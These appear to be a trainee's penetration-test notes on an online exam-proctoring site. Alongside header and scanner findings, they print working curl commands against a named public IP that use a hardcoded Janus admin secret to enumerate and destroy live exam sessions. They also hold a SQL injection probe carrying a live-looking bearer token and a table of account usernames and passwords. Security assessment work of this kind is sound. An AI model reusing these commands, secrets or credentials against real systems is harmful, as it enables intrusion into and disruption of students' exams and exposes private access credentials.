Given Link - https://assessments.edusphere.in/login

1. went to https://edusphere.in/ 
   the site looks its work on progress 
2. Got the ip address  43.204.5.92

### HTTP Security Headers

| Header                               | Status  | Risk / Recommendation                                                                             |
| ------------------------------------ | ------- | ------------------------------------------------------------------------------------------------- |
| **X-Frame-Options**                  | Missing | Could allow clickjacking attacks. Recommend setting `DENY` or `SAMEORIGIN`.                       |
| **Strict-Transport-Security (HSTS)** | Missing | Without HSTS, users could be downgraded to HTTP. Recommend enabling with long max-age.            |
| **X-Content-Type-Options**           | Missing | Could allow MIME type sniffing. Recommend `nosniff`.                                              |
| **Content-Encoding = deflate**       | Present | May make server partially susceptible to BREACH attacks. Consider reviewing compression settings. |



---

sensitive information disclosure 

url = view-source:https://assessments.edusphere.in/dashboard

got this 
{"appType":"GATEWAY","server":"UP","db":"UP","acceptingEvents":"TRUE","routingEvents":"TRUE","mode":"NORMAL","backendConfigMode":"API","lastSync":"2025-09-22T13:36:46Z","pulsar":"UP","dependencies":[{"name":"backendConfig","ready":true},{"name":"transformerFeatures","ready":true},{"name":"botDetector","ready":true},{"name":"eventsProducerCreated","ready":true},{"name":"procErrProducerCreated","ready":true}]}

|Key / Section|Meaning|
|---|---|
|**appType:** `"GATEWAY"`|This node is the **API gateway** (the front door that routes requests to micro-services).|
|**server:** `"UP"`|The gateway process itself is running.|
|**db:** `"UP"`|The database connection is healthy and reachable.|
|**acceptingEvents:** `"TRUE"`|It’s currently able to receive inbound event messages.|
|**routingEvents:** `"TRUE"`|It’s actively forwarding (routing) those events downstream.|
|**mode:** `"NORMAL"`|No maintenance or degraded mode; normal operation.|
|**backendConfigMode:** `"API"`|Configuration is coming from the backend API (not from a local file, etc.).|
|**lastSync:** `"2025-09-22T13:36:46Z"`|The last time the gateway successfully synced its configuration—here, a UTC timestamp.|
|**pulsar:** `"UP"`|Connection to **Apache Pulsar** (a message-queue/streaming system) is healthy.|
|**dependencies:** _array_|Lists other internal components and their status:|
|• **backendConfig**|Service that provides runtime config.|
|• **transformerFeatures**|Likely a module that transforms or enriches event data.|
|• **botDetector**|Anti-bot detection module.|
|• **eventsProducerCreated**|Producer that publishes normal events to Pulsar/Kafka/etc.|
|• **procErrProducerCreated**|Producer that sends processing-error events.|
|All show `"ready": true`, meaning each dependency is initialized and running.||

### What you’ve got

- A **status/health-check endpoint output** showing that every major subsystem—database, event routing, messaging queue (Pulsar), and various internal services—is **online and functioning normally**.
    
- The timestamp (`lastSync`) can help ops teams confirm when the gateway last reloaded or fetched configuration.
    

From a security or VAPT perspective, this endpoint reveals **environment and service details** (names of internal modules, confirmation of Pulsar usage, etc.).  
That information can be useful for system administrators and for you when writing your assessment report: it’s an **information-disclosure finding** (sensitive operational details exposed to anyone who can reach this URL).



---


NetRange:       104.16.0.0 - 104.31.255.255
CIDR:           104.16.0.0/12
NetName:        CLOUDFLARENET
NetHandle:      NET-104-16-0-0-1
Parent:         NET104 (NET-104-0-0-0-0)
NetType:        Direct Allocation
OriginAS:       
Organization:   Cloudflare, Inc. (CLOUD14)
RegDate:        2014-03-28
Updated:        2024-09-04
Comment:        All Cloudflare abuse reporting can be done via https://www.cloudflare.com/abuse
Comment:        Geofeed: https://api.cloudflare.com/local-ip-ranges.csv
Ref:            https://rdap.arin.net/registry/ip/104.16.0.0


NetRange:       205.254.160.0 - 205.254.191.255
CIDR:           205.254.160.0/19
NetName:        COGENT-205-254-160-19
NetHandle:      NET-205-254-160-0-1
Parent:         NET205 (NET-205-0-0-0-0)
NetType:        Direct Allocation
OriginAS:       
Organization:   AGIS (AGIS)
RegDate:        1995-05-12
Updated:        2011-05-27
Comment:        This block is non-portable
Ref:            https://rdap.arin.net/registry/ip/205.254.160.0


NetRange:       172.253.0.0 - 172.253.255.255
CIDR:           172.253.0.0/16
NetName:        GOOGLE
NetHandle:      NET-172-253-0-0-1
Parent:         NET172 (NET-172-0-0-0-0)
NetType:        Direct Allocation
OriginAS:       
Organization:   Google LLC (GOGL)
RegDate:        2013-04-04
Updated:        2013-04-04
Ref:            https://rdap.arin.net/registry/ip/172.253.0.0



Good Evening, 
Introduction- Ayush Jha (Trainee)
Activity for the day:-
1. Web application testing "assessments.edusphere.in". 
Project Manager:  Kiran Sir 
Reporting Manager: Biswajeet Sir




[sourceleaks] [http] [medium] https://assessments.edusphere.in/results/

[some-PIIs] [http] [medium] https://assessments.edusphere.in/results [""]

[tongda_sqli2022] [http] [high] https://assessments.edusphere.in/results/general/management_center/portal/oa_engine/engine_manage_bulletin_number/query.php

[CVE-2019-19985] [http] [medium] https://assessments.edusphere.in/results/wp-admin/admin.php?page=download_report&report=users&status=all

# Test basic SQL injection
curl -k -H "Authorization: Bearer eyJhbGciOiJIUzM4NCJ9.eyJuYW1lIjoiYXNfcmVzdWx0MSIsImlkIjoiNGZlYmM2NzItNDAzZi00NzEyLWIyZDAtMjNjM2JhNTZjYTliIiwiZW1haWwiOiJhc19yZXN1bHQxQHVwZ3JhZC5jb20iLCJ1c2VybmFtZSI6ImFzX3Jlc3VsdDEiLCJyb2xlcyI6WyJST0xFX1JFU1VMVCJdLCJzdWIiOiJhc19yZXN1bHQxIiwiaWF0IjoxNzU4NjM0NTkwLCJleHAiOjE3NjM4MTg1OTB9.5nOQLm451kUjLnCtJw1P5egn7nwYQqTMiwYKmanEiFVFttgjomIpzYtqPxczGBIq" \
"https://assessments.edusphere.in/results/general/management_center/portal/oa_engine/engine_manage_bulletin_number/query.php?bulletin_number=1'"




http://65.1.154.29:7088/admin 
for noSQL


# 🔴 **CRITICAL SECURITY FINDINGS - VAPT ANALYSIS**

## **📊 SEVERITY ASSESSMENT: CRITICAL (CVSS 9.8+)**

## **🔍 WHAT YOU FOUND:**

### **1. Hardcoded Janus Admin Credentials**

javascript

admin_secret:"janusoverlord"

- **Critical vulnerability** - Full administrative access to WebRTC infrastructure
    

### **2. Internal Infrastructure Exposure**

javascript

fetch("http://65.1.154.29:7088/admin"

- Internal server IP and port exposed
    
- Direct database/internal service access patterns
    

### **3. Business Logic Flaws**

- Session limit bypass logic (`<= 600` sessions)
    
- Proctor/user role manipulation opportunities
    
- Room joining without proper validation

---

# **ACTIVE SESSION DISCOVERED**
curl -X POST http://65.1.154.29:7088/admin -H "Content-Type: application/json" -d '{"janus":"list_sessions","transaction":"abc123","admin_secret":"janusoverlord"}'
{
   "janus": "success",
   "transaction": "abc123",
   "sessions": [
      5331514961762402
   ]
}                   

VULNERABILITY DESCRIPTION:
-------------------------
Hardcoded Janus admin credentials exposed in client-side JavaScript,
providing full administrative access to WebRTC infrastructure supporting
online exam proctoring system.

TECHNICAL EVIDENCE:
------------------
✅ Admin API Access Confirmed:
   curl -X POST http://65.1.154.29:7088/admin \
     -d '{"janus":"list_sessions","admin_secret":"janusoverlord"}'

✅ Response Confirmed Active Session:
   {
     "janus": "success",
     "sessions": [5331514961762402]  # ACTIVE EXAM SESSION
   }

EXPOSED CREDENTIALS:
-------------------
- Admin Secret: janusoverlord
- Endpoint: http://65.1.154.29:7088/admin
- Port: 7088 (Janus Admin API)

DEMONSTRATED ATTACK VECTORS:
---------------------------
1. SESSION ENUMERATION:
  `` curl -X POST http://65.1.154.29:7088/admin \
     -d '{"janus":"list_sessions","admin_secret":"janusoverlord"}'````
     
     
response 
curl -X POST http://65.1.154.29:7088/admin -H "Content-Type: application/json" -d '{"janus":"list_sessions","transaction":"abc123","admin_secret":"janusoverlord"}'
{
   "janus": "success",
   "transaction": "abc123",
   "sessions": [
      5354144171464575
   ]
}



2. SESSION TERMINATION:
   `curl -X POST http://65.1.154.29:7088/admin \
     -d '{"janus":"destroy_session","admin_secret":"janusoverlord","session_id":5331514961762402}'``

3. REAL-TIME MONITORING:
   - Eavesdrop on video/audio streams
   - Join proctoring sessions unnoticed
   - Monitor student exam activity

---

poc

this was the captured request 
```GET /assets/index-D4bOCOzN.js HTTP/2
Host: assessments.edusphere.in
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://assessments.edusphere.in/dashboard
Sec-Fetch-Dest: script
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
If-Modified-Since: Wed, 24 Sep 2025 08:32:26 GMT
If-None-Match: W/"1824213-1758702746878"
Te: trailers

```

![[Pasted image 20250924164643.png]]




response contained 

![[Pasted image 20250924164757.png]]



```
AllChats())},[R,T]),H=ce=>textRoomService.getParticipants()[ce],re=async()=>{try{const ge=await(await fetch("http://65.1.154.29:7088/admin",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({janus:"list_sessions",transaction:"123abcXYZ",admin_secret:"janusoverlord"})})).json();return(ge.sessions?ge.sessions.length:0)<=600}catch(ce){return console.error("Failed to check Janus session count:",ce),!0}};async function le(){if(S!=="PROCTOR"&&!await re()){console.warn("Janus session limit exceeded, skipping connection");return}t(updateHasJoinedJanusRooms(!1)),D(!1),$.resetService(),textRoomService.resetService()
```


---

from the Janus WebRTC 
```curl -X POST "http://65.1.154.29:7088/admin" \
  -H "Content-Type: application/json" \
  -d '{
    "janus": "info",
    "transaction": "txn789",
    "admin_secret": "janusoverlord"
  }'
{
   "janus": "server_info",
   "transaction": "txn789",
   "name": "Janus WebRTC Server",
   "version": 1302,
   "version_string": "1.3.2",
   "author": "Meetecho s.r.l.",
   "commit-hash": "fff7b31335cd5e679a1077e25c475424cc583201",
   "compile-time": "Thu Mar 13 10:05:52 UTC 2025",
   "log-to-stdout": true,
   "log-to-file": false,
   "data_channels": true,
   "accepting-new-sessions": true,
   "session-timeout": 60,
   "reclaim-session-timeout": 0,
   "candidates-timeout": 45,
   "server-name": "MyJanusInstance",
   "local-ip": "10.201.51.135",
   "public-ip": "3.109.200.202",
   "public-ips": [
      "3.109.200.202",
      "65.1.154.29"
   ],
   "ipv6": false,
   "ice-lite": false,
   "ice-tcp": false,
   "ice-nomination": "aggressive",
   "ice-consent-freshness": false,
   "ice-keepalive-conncheck": false,
   "hangup-on-failed": false,
   "full-trickle": false,
   "mdns-enabled": true,
   "min-nack-queue": 500,
   "nack-optimizations": false,
   "twcc-period": 100,
   "dtls-mtu": 1200,
   "stun-server": "74.125.250.129:19302",
   "turn-server": "99.234.92.103:80",
   "static-event-loops": 0,
   "api_secret": false,
   "auth_token": false,
   "event_handlers": false,
   "opaqueid_in_api": false,
   "dependencies": {
      "glib2": "2.80.0",
      "jansson": "2.14",
      "libnice": "0.1.22.1",
      "libsrtp": "libsrtp2 2.2.0",
      "libcurl": "8.5.0",
      "crypto": "OpenSSL 3.0.13 30 Jan 2024"
   },
   "transports": {
      "janus.transport.http": {
         "name": "JANUS REST (HTTP/HTTPS) transport plugin",
         "author": "Meetecho s.r.l.",
         "description": "This transport plugin adds REST (HTTP/HTTPS) support to the Janus API via libmicrohttpd.",
         "version_string": "0.0.2",
         "version": 2
      },
      "janus.transport.nanomsg": {
         "name": "JANUS Nanomsg transport plugin",
         "author": "Meetecho s.r.l.",
         "description": "This transport plugin adds Nanomsg support to the Janus API.",
         "version_string": "0.0.1",
         "version": 1
      },
      "janus.transport.websockets": {
         "name": "JANUS WebSockets transport plugin",
         "author": "Meetecho s.r.l.",
         "description": "This transport plugin adds WebSockets support to the Janus API via libwebsockets.",
         "version_string": "0.0.1",
         "version": 1
      }
   },
   "events": {},
   "loggers": {},
   "plugins": {
      "janus.plugin.audiobridge": {
         "name": "JANUS AudioBridge plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a plugin implementing an audio conference bridge for Janus, mixing Opus streams.",
         "version_string": "0.0.13",
         "version": 13
      },
      "janus.plugin.recordplay": {
         "name": "JANUS Record&Play plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a trivial Record&Play plugin for Janus, to record WebRTC sessions and replay them.",
         "version_string": "0.0.5",
         "version": 5
      },
      "janus.plugin.videoroom": {
         "name": "JANUS VideoRoom plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a plugin implementing a videoconferencing SFU (Selective Forwarding Unit) for Janus, that is an audio/video router.",
         "version_string": "0.0.10",
         "version": 10
      },
      "janus.plugin.textroom": {
         "name": "JANUS TextRoom plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a plugin implementing a text-only room for Janus, using DataChannels.",
         "version_string": "0.0.2",
         "version": 2
      },
      "janus.plugin.nosip": {
         "name": "JANUS NoSIP plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a simple RTP bridging plugin that leaves signalling details (e.g., SIP) up to the application.",
         "version_string": "0.0.1",
         "version": 1
      },
      "janus.plugin.videocall": {
         "name": "JANUS VideoCall plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a simple video call plugin for Janus, allowing two WebRTC peers to call each other through a server.",
         "version_string": "0.0.6",
         "version": 6
      },
      "janus.plugin.sip": {
         "name": "JANUS SIP plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a simple SIP plugin for Janus, allowing WebRTC peers to register at a SIP server and call SIP user agents through a Janus instance.",
         "version_string": "0.0.9",
         "version": 9
      },
      "janus.plugin.echotest": {
         "name": "JANUS EchoTest plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a trivial EchoTest plugin for Janus, just used to showcase the plugin interface.",
         "version_string": "0.0.7",
         "version": 7
      },
      "janus.plugin.streaming": {
         "name": "JANUS Streaming plugin",
         "author": "Meetecho s.r.l.",
         "description": "This is a streaming plugin for Janus, allowing WebRTC peers to watch/listen to pre-recorded files or media generated by an external source.",
         "version_string": "0.0.10",
         "version": 10
      }
   }
}                 
```

Name: Janus WebRTC Server

Version: 1.3.2 (1302)

Author: Meetecho s.r.l.

Commit hash: fff7b31335cd5e679a1077e25c475424cc583201

Compile time: Thu Mar 13 10:05:52 UTC 2025

Server instance name: MyJanusInstance

Public IPs: 3.109.200.202, 65.1.154.29

Local IP: 10.201.51.135

---


# Api Informations 

- **Exam admin service -** 
- **Exam Service-**
- **WebRTC-** 
- **Media Services-** 


credentials

| Username      | Password    |
| ------------- | ----------- |
| as_learner.51 | password123 |
| as_learner.52 | password123 |
| proctor.9     | password123 |
| proctor.10    | password123 |
| evaluator.9   | password123 |
| evaluator.10  | password123 |
| as_result1    | password123 |



